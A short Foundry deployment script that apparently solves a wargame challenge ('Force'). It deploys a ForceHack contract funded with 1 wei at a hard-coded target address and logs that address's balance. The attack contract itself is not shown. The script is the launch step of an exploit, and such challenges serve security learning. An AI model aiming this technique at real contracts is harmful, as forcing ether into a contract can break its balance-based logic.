//SPDX-License-Identifier:MIT
pragma solidity ^0.8.30;

import {Script, console} from "forge-std/Script.sol";
import {ForceHack} from "../src/ForceHack.sol";

contract DeployForceHack is Script {
    function run() public {
        address payable target = payable(
            0x68C30F07b8CDa2794d9822Cc0871F718f663d725
        );
        vm.startBroadcast();
        ForceHack forceHack = new ForceHack{value: 1 wei}(target);
        vm.stopBroadcast();
        console.log(address(target).balance);
    }
}
